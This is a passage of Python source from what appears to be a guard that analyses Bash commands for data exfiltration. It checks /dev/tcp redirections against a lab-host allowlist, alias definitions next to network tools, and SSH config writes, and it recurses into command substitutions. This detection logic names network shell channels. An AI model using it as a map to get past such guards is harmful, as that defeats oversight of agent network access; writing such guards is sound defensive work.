    ops = rest[1:]
    if any(o == "-r" or (o.startswith("-") and not o.startswith("--") and "r" in o[1:])
           for o in ops):
        return set(SSH_FAMILY)
    names, i = set(), 0
    while i < len(ops):
        op = ops[i]
        if op == "-p":
            i += 2
            continue
        if op.startswith("-"):
            i += 1
            continue
        if op in SSH_FAMILY:
            names.add(op)
        i += 1
    return names


def _config_write_dests(prog, args):
    """The local destination operands of a copy tool, or ``None`` when its
    argument shape is ambiguous."""
    if prog == "scp":
        operands = [a for a in args if not (a.startswith("-") and a != "-")]
        if not operands:
            return []
        last = operands[-1]
        if "://" in last or _REMOTE_SPEC.match(last):
            return []
        return [last]
    return _copy_destinations(prog, args)


def _config_write_effect(argv, redirects, cwd):
    """How a command could affect the SSH config chain, for the TOCTOU poison
    check (owner decision 3): ``("safe", ())`` when it is proven not to write,
    ``("writes", [(token, cwd), ...])`` for writes whose target is known, or
    ``("poison", ())`` when it is not proven to leave the chain untouched."""
    real = _unwrap(argv)
    prog = os.path.basename(real[0]) if real else ""
    targets = [(target, cwd) for target in redirects]
    if prog in _CONFIG_WRITE_TOOLS:
        dests = _config_write_dests(prog, real[1:])
        if dests is None:
            return "poison", ()
        return "writes", targets + [(dest, cwd) for dest in dests]
    if prog == "sftp":
        return "poison", ()
    if redirects:
        return "writes", targets
    if not prog or prog in _CONFIG_READONLY:
        return "safe", ()
    return "poison", ()


def analyze_command(command, ctx, depth=0):
    """Return a block reason for ``command``, or '' when it may run."""
    if not command or not command.strip():
        return ""
    if depth > MAX_NESTING_DEPTH:
        return "command nesting deeper than the guard follows; denied"
    for m in _DEV_TCP.finditer(command):
        if not ctx.allowlist.is_lab_host(m.group(1)):
            return f"/dev/tcp redirection to {m.group(1)!r}, which is not an allowlisted lab host"
    stripped, heredocs = _split_heredocs(command)
    bodies = [body for body, _ in heredocs]
    # Comments and line continuations come out, and every substitution the
    # shell performs is replaced by a placeholder and kept aside: what runs
    # inside one is a command like any other and is analyzed as one below.
    try:
        masked, substitutions = split_substitutions(stripped)
    except GuardError as exc:
        return str(exc)
    # Continuations are joined only now, so a /dev/tcp path split across
    # lines is checked again as the shell will see it.
    for m in _DEV_TCP.finditer(masked):
        if not ctx.allowlist.is_lab_host(m.group(1)):
            return f"/dev/tcp redirection to {m.group(1)!r}, which is not an allowlisted lab host"
    for body, expands in heredocs:
        if expands:
            try:
                substitutions += heredoc_substitutions(body)
            except GuardError as exc:
                return str(exc)
    # shlex treats a newline as whitespace, but in a shell it ends the
    # command.
    masked = masked.replace("\n", " ; ")
    tokens = _tokenize(masked)
    if tokens is None:
        return "the command's quoting cannot be parsed; an unreadable command does not run"
    if _DEFINITION.search(masked) and (_NETWORK_WORD.search(stripped) or any(
            os.path.basename(t) in ALWAYS_BLOCKED for t in tokens)):
        return "alias/function definition alongside a network tool; indirection is denied"
    commands = _simple_commands(tokens)
    has_substitution = bool(substitutions)
    # A `cd` earlier in the same command line changes where relative paths
    # resolve for everything after it, so the effective directory is
    # tracked through the list. A target that cannot be known statically
    # leaves it None, and anything that then needs it fails closed.
    # A subshell's `cd` ends with the subshell, so the directory in force
    # when each `( … )` group opened is restored when it closes — including
    # when the next command is already inside a sibling group.
    cwd = ctx.command_cwd
    open_groups = []
    # SSH line-level state accumulated across the earlier commands on this line:
    # the refused-environment names they set, the ssh-family lookups a `hash`
    # builtin redefined, the writes that may have reached the config chain, and
    # whether any earlier command is not proven to leave the chain untouched.
    env_names, hashed, writes, poison = set(), set(), [], False
    try:
        for argv, piped, heredoc, subshells, redirects in commands:
            shared = 0
            while (shared < len(open_groups) and shared < len(subshells)
                   and open_groups[shared][0] == subshells[shared]):
                shared += 1
            while len(open_groups) > shared:
                cwd = open_groups.pop()[1]
            for group in subshells[shared:]:
                open_groups.append((group, cwd))
            _check_redirect_targets(redirects, cwd)
            if not argv or os.path.basename(argv[0]) in ("cd", "pushd"):
                # No program to dispatch, but the shell still writes each
                # redirection target, so a later ssh must see it as a config write.
                writes.extend((target, cwd) for target in redirects)
                if argv:
                    cwd = _follow_cd(argv, cwd)
                continue
            own_writes = tuple((target, cwd) for target in redirects)
            ssh_ctx = ctx.for_ssh_line(cwd, frozenset(env_names), frozenset(hashed),
                                       tuple(writes) + own_writes, poison)
            _check_simple_command(argv, piped, heredoc, bodies, ssh_ctx, depth,
                                  has_substitution, analyze_command)
            env_names |= _preceding_env_names(argv)
            hashed |= _preceding_hashed_names(argv)
            effect, targets = _config_write_effect(argv, redirects, cwd)
            if effect == "poison":
                poison = True
            elif effect == "writes":
                writes.extend(targets)
    except _GuardError as exc:
        return str(exc)
    # A substitution runs in whatever directory the line had reached by
    # then, which is not tracked per substitution: once the line changes
    # directory, its substitutions are analyzed with the directory unknown,
    # so anything that depends on it fails closed.
    changes_directory = any(argv and os.path.basename(argv[0]) in ("cd", "pushd")
                            for argv, _, _, _, _ in commands)
    body_ctx = ctx.at(None) if changes_directory else ctx
    for body in substitutions:
        reason = analyze_command(body, body_ctx, depth + 1)
        if reason:
            return f"inside a command substitution: {reason}"
    return ""


def bash_targets(command, ctx):
    """Audit summary of the network-relevant programs in ``command``."""
    stripped, _ = _strip_heredoc_bodies(command)
    tokens = _tokenize(stripped) or []
    names = []
    for argv, _, _, _, _ in _simple_commands(tokens):
        unwrapped = _unwrap(argv)
        if unwrapped:
            names.append(os.path.basename(unwrapped[0]))
    return " ".join(names)[:200]


# Backward-compatible alias: earlier callers raised ``_GuardError``
# because each module had its own stub. They now share ``GuardError``
# from ``exfil_bash_lex``; this alias keeps any code that named the
# local stub still working.
_GuardError = GuardError


class BashContext:
    """What the Bash analysis needs from the outside world.

    The ``ssh_*`` fields carry the SSH resolver's line-level state — names
    overridden, ssh-family lookups redefined by ``hash``, and writes that may
    have reached the config chain earlier on the same command line — tracked by
    ``analyze_command`` and read by ``_check_ssh_family`` so resolution fails
    closed on any of them.
    """

    def __init__(self, allowlist, git, project_toplevel, command_cwd,
                 ssh_env_names=frozenset(), ssh_hashed_names=frozenset(),
                 ssh_chain_writes=(), ssh_chain_poison=False):
        self.allowlist = allowlist
        self.git = git
        self.project_toplevel = project_toplevel
        self.command_cwd = command_cwd
        self.ssh_env_names = ssh_env_names
        self.ssh_hashed_names = ssh_hashed_names
        self.ssh_chain_writes = ssh_chain_writes
        self.ssh_chain_poison = ssh_chain_poison

    def at(self, cwd):
        """The same context with a different effective working directory
        (``None`` when a ``cd`` made it undeterminable)."""
        return BashContext(self.allowlist, self.git, self.project_toplevel, cwd,
                           self.ssh_env_names, self.ssh_hashed_names,
                           self.ssh_chain_writes, self.ssh_chain_poison)

    def for_ssh_line(self, cwd, env_names, hashed_names, chain_writes, chain_poison):
        """The same context carrying the SSH resolver's line-level state."""
        return BashContext(self.allowlist, self.git, self.project_toplevel, cwd,
                           env_names, hashed_names, chain_writes, chain_poison)

    def require_cwd(self, what):
        """The effective working directory, or a block when it is unknown."""
        if self.command_cwd is None:
            raise GuardError(f"{what}: the working directory could not be determined after a "
                             f"`cd` whose target is computed at run time; run the command "
                             f"from a literal directory")
        return self.command_cwd

    def project_origin(self):
        """owner/repo of this project's origin, or None."""
        rc, url = self.git.run(["remote", "get-url", "origin"], cwd=self.project_toplevel)
        return owner_repo(url) if rc == 0 else None